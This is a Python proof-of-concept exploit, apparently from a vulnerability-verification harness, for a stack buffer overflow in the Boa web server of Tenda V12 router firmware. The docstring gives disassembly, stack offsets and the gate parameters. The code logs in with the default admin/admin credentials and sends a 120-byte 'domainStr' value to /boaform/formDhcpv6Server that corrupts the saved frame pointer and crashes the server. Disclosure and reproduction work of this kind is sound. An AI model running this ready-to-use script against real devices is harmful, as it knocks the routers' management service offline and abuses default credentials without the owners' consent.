#!/usr/bin/env python3
"""VULN-v12-cmdi1-formdhcpv6-domainstr -- Tenda V12 V56.1.1.11 /boaform/formDhcpv6Server `domainStr` stack buffer overflow.

Component: vendor Boa (Boa/0.93.15, /bin/boa, unmodified MIPS32 big-endian binary)
Handler  : formDhcpv6 @ 0x466960 (registered by boaFormDefine as /boaform/formDhcpv6Server,
           call site 0x425274)

Root cause (static, from work/rootfs/bin/boa):
  The same handler as VULN-v12-cmdi1-formdhcpv6 (nameServerIP), but the sibling "domain
  search list" branch has the same bug: boaGetVar("domainStr") is copied with strcpy()
  into the same local buffer (fp+0xa8) with no length check:

      0x467838  addiu $t8, $fp, 0xa8      ; dst = fp+0xa8
      0x46783c  move  $a0, $t8
      0x467840  lw    $a1, 0x3c($fp)      ; boaGetVar(req,"domainStr","")
      0x467844  lw    $t8, -0x6efc($gp)   ; GOT[strcpy] = 0x4cf420
      0x467848  move  $t9, $t8
      0x46784c  jalr  $t9                 ; strcpy(fp+0xa8, domainStr)

  formDhcpv6 frame: 0x128 (0x46696c addiu $sp,$sp,-0x128), saved $ra at 0x124($sp),
  saved $fp at 0x120($sp).  From the copy destination fp+0xa8: saved $fp = 0x78 (120)
  bytes, saved $ra = 0x7c (124) bytes.

  The branch is the DHCPv6 "domain search list" chain 0x194:
      0x4676b4  boaGetVar(req, "addDomain", "")   ; non-empty -> enter (0x4676e8 beqz -> 0x467a08)
      0x4676f0  mib_chain_total(0x194)
      0x467718  boaGetVar(req, "domainStr", "")   ; -> sw $v0, 0x3c($fp)
      0x467748  loop mib_chain_get(0x194, i, fp+0xa8) + strcmp(fp+0xa8, domainStr)
      0x46784c  strcpy(fp+0xa8, domainStr)        ; then mib_chain_add(0x194, fp+0xa8) @0x46786c

  Gate sequence from the handler entry (same as the sibling PoC):
      dhcpdenable=2 (mib_set(0xc6), then mib_get(0xc6)==2 at 0x466b40)
      save / delAllNameServer / delNameServer / addNameServer all empty
      delAllDomain / delDomain all empty  ->  addDomain branch (0x4674e8 beqz -> 0x4676b4)
  => send dhcpdenable=2 & addDomain=1 & domainStr=<value>

Observed behaviour on this image (each run against a fresh container):
  domainStr=119 bytes -> HTTP 301, Boa stays alive (NUL ends one byte before saved $fp)
  domainStr=120 bytes -> HTTP 301 then Boa dies (NUL lands on saved $fp at fp+0x120;
                        corrupted frame pointer makes the function return crash)
  after the trigger, GET /admin/login.asp gets RST (Boa dead)

Prerequisites: admin session (Boa remembers the auth by source IP, no cookie) with the
default credentials admin/admin.

Usage:
    python3 poc/vuln-v12-cmdi1-formdhcpv6-domainstr.py --target http://127.0.0.1:56879
    python3 poc/vuln-v12-cmdi1-formdhcpv6-domainstr.py --target 127.0.0.1 --port 56879

The container must be freshly started: the trigger kills Boa, and the image's supervisor
does not bring it back on its own.  Every request carries the X-Repro-Nonce header
(from $REPRO_NONCE) so the captured pcap is bound to this verification run.
"""

import argparse
import json
import os
import socket
import sys
import time
import traceback
import urllib.parse

DEFAULT_USER = "admin"
DEFAULT_PASS = "admin"

PATH = "/boaform/formDhcpv6Server"
FIELD = "domainStr"
# gates required by formDhcpv6 to reach the addDomain branch
GATE = {"dhcpdenable": "2", "addDomain": "1"}
CONTROL_VALUE = "example.com"
SUBMIT_URL = "/dhcpv6.asp"

# offsets from the strcpy destination (fp+0xa8) to the saved frame slots
OFF_SAVED_FP = 0x78   # 120 bytes  (0x120 - 0xa8)
OFF_SAVED_RA = 0x7c   # 124 bytes  (0x124 - 0xa8)
TRIGGER_LEN = OFF_SAVED_FP        # 120 -> NUL lands on the saved $fp
SAFE_LEN = OFF_SAVED_FP - 1       # 119 -> NUL ends one byte short of $fp


def nonce():
    """Nonce of this verification run (set by repro-verify.sh / capture-pcap.sh)."""
    return os.environ.get("REPRO_NONCE", "").strip()


class Resp:
    def __init__(self, raw):
        self.raw = raw
        self.status = None
        self.headers = {}
        self.body = raw
        if raw.startswith(b"HTTP/"):
            head, _, body = raw.partition(b"\r\n\r\n")
            self.body = body
            lines = head.split(b"\r\n")
            parts = lines[0].split(b" ")
            if len(parts) >= 2 and parts[1].isdigit():
                self.status = int(parts[1])
            for ln in lines[1:]:
                if b":" in ln:
                    k, v = ln.split(b":", 1)
                    self.headers[k.decode("latin1").strip().lower()] = \
                        v.decode("latin1").strip()

    @property
    def location(self):
        return self.headers.get("location", "")

    def text(self, limit=200):
        return self.body[:limit].decode("latin1", "replace").replace("\n", " ")


def http_raw(host, port, method, path, headers=None, body=b"", timeout=8):
    """One HTTP/1.0 request on a fresh socket, no proxy, X-Repro-Nonce attached."""
    hdrs = {
        "Host": "%s:%s" % (host, port),
        "Connection": "close",
    }
    if nonce():
        hdrs["X-Repro-Nonce"] = nonce()
    for k, v in (headers or {}).items():
        hdrs[k] = v
    if body:
        hdrs["Content-Length"] = str(len(body))
    req = ("%s %s HTTP/1.0\r\n" % (method, path)).encode("latin1")
    for k, v in hdrs.items():
        req += ("%s: %s\r\n" % (k, v)).encode("latin1")
    req += b"\r\n" + body
    try:
        with socket.create_connection((host, port), timeout=timeout) as s:
            s.settimeout(timeout)
            s.sendall(req)
            data = b""
            while True:
                try:
                    chunk = s.recv(65536)
                except socket.timeout:
                    break
                if not chunk:
                    break
                data += chunk
        return Resp(data), None
    except Exception as e:
        return None, "%s: %s" % (type(e).__name__, e)


def post_form(host, port, path, fields, timeout=10):
    body = urllib.parse.urlencode(fields, encoding="latin1").encode("latin1")
    return http_raw(host, port, "POST", path,
                    headers={"Content-Type": "application/x-www-form-urlencoded"},
                    body=body, timeout=timeout)


def login(host, port, user, password):
    return post_form(host, port, "/boaform/admin/formLogin",
                     {"save": "Login", "username": user, "password": password,
                      "timezone": "0", "dst_enabled": "0",
                      "submit-url": "/admin/login.asp"})


def is_alive(host, port, timeout=2.0):
    r, err = http_raw(host, port, "GET", "/admin/login.asp", timeout=timeout)
    return bool(r is not None and r.status == 200)


class Checks:
    def __init__(self):
        self.items = []

    def add(self, name, ok, evidence=""):
        ok = bool(ok)
        self.items.append({"name": name, "ok": ok, "evidence": str(evidence)[:400]})
        print(("[PASS] " if ok else "[FAIL] ") + name +
              (": " + str(evidence)[:400] if evidence else ""))
        return ok

    @property
    def all_ok(self):
        return bool(self.items) and all(i["ok"] for i in self.items)


def finish(verdict, evidence, code=None):
    verdict = verdict if verdict in ("PASS", "FAIL", "UNVERIFIED") else "UNVERIFIED"
    evidence = str(evidence).replace("\n", " ").strip()
    if verdict == "PASS" and not evidence:
        verdict, evidence = "FAIL", "PASS 缺少证据说明"
    print("REPRO_VERDICT: %s %s" % (verdict, evidence))
    if code is None:
        code = 0 if verdict == "PASS" else (4 if verdict == "UNVERIFIED" else 1)
    sys.exit(code)


def main():
    ap = argparse.ArgumentParser()
    ap.add_argument("--target", required=True, help="host or http://host:port")
    ap.add_argument("--port", type=int, default=None)
    ap.add_argument("--user", default=DEFAULT_USER)
    ap.add_argument("--password", default=DEFAULT_PASS)
    ap.add_argument("--json", action="store_true")
    args = ap.parse_args()

    host, port = args.target, args.port
    if "://" in host:
        host = host.split("://", 1)[1]
    if port is None and host.count(":") == 1:
        host, p = host.rsplit(":", 1)
        port = int(p)
    if port is None:
        port = 80
    host = host.strip("/")
    print("target=%s port=%s path=%s field=%s" % (host, port, PATH, FIELD))

    checks = Checks()

    # --- 0. baseline: the service answers the login page -------------------
    if not checks.add("基线：/admin/login.asp HTTP 200（Boa 在线）", is_alive(host, port)):
        finish("FAIL", "Boa 未在 %s:%s 响应登录页（服务未就绪或已崩溃）" % (host, port))

    # --- 1. admin session (Boa tracks authorisation by client IP) ----------
    r, err = login(host, port, args.user, args.password)
    st = r.status if r is not None else 0
    checks.add("登录 admin/admin 成功",
               r is not None and st in (200, 301, 302),
               "HTTP %s location=%s %s" % (st, r.location if r else "", err or ""))

    # --- 2. control: a short domainStr is accepted and Boa survives -----
    fields = dict(GATE)
    fields[FIELD] = CONTROL_VALUE
    fields["submit-url"] = SUBMIT_URL
    r, err = post_form(host, port, PATH, fields)
    st = r.status if r is not None else 0
    ok_control = (r is not None and st in (200, 301, 302) and is_alive(host, port))
    checks.add("对照：dhcpdenable=2 & addDomain=1 & %s=%s（%d 字节）→ HTTP %s 且 Boa 存活"
               % (FIELD, CONTROL_VALUE, len(CONTROL_VALUE), st),
               ok_control, "HTTP %s location=%s body=%r %s"
               % (st, r.location if r else "", r.text(80) if r else "", err or ""))

    # --- 3. control at the boundary: 119 bytes (NUL ends at fp+0x11f) ------
    fields = dict(GATE)
    fields[FIELD] = "A" * SAFE_LEN
    fields["submit-url"] = SUBMIT_URL
    r, err = post_form(host, port, PATH, fields)
    st = r.status if r is not None else 0
    ok_safe = (r is not None and st in (200, 301, 302) and is_alive(host, port))
    checks.add("对照：%s=%d 字节（差 1 字节到 saved $fp@fp+0x120）→ HTTP %s 且 Boa 存活"
               % (FIELD, SAFE_LEN, st),
               ok_safe, "HTTP %s location=%s %s"
               % (st, r.location if r else "", err or ""))

    # --- 4. trigger: 120 bytes -> NUL lands on saved $fp (fp+0x120) --------
    fields = dict(GATE)
    fields[FIELD] = "A" * TRIGGER_LEN
    fields["submit-url"] = SUBMIT_URL
    r, err = post_form(host, port, PATH, fields)
    st = r.status if r is not None else 0
    # The handler answers (redirect) and then dies when restoring the corrupted frame.
    dead = False
    probe = []
    for _ in range(3):
        if not is_alive(host, port, timeout=1.5):
            dead = True
            probe.append("connect-failed")
            break
        probe.append("alive")
        time.sleep(0.5)
    checks.add("触发：%s=%d 字节（NUL 落在 saved $fp@fp+0x120）→ Boa 进程死亡"
               % (FIELD, TRIGGER_LEN),
               dead, "trigger HTTP %s probes=%s err=%s" % (st, ",".join(probe), err or ""))

    if args.json:
        print(json.dumps({"checks": checks.items}, ensure_ascii=False, indent=2))

    ok = checks.all_ok
    evidence = (
        "formDhcpv6 domainStr strcpy@0x46784c(fp+0xa8, boaGetVar 'domainStr') frame=0x128 "
        "saved $fp@0x120/$ra@0x124; control example.com and 119B -> HTTP 301 alive; "
        "trigger 120B -> Boa dies, later GET /admin/login.asp connect-failed"
    )
    finish("PASS" if ok else "FAIL", evidence if ok else
           "formDhcpv6-domainstr overflow check failed: " + "; ".join(
               i["name"] for i in checks.items if not i["ok"]))


if __name__ == "__main__":
    try:
        main()
    except SystemExit:
        raise
    except Exception as e:
        traceback.print_exc()
        finish("FAIL", "PoC 异常: %s: %s" % (type(e).__name__, e))
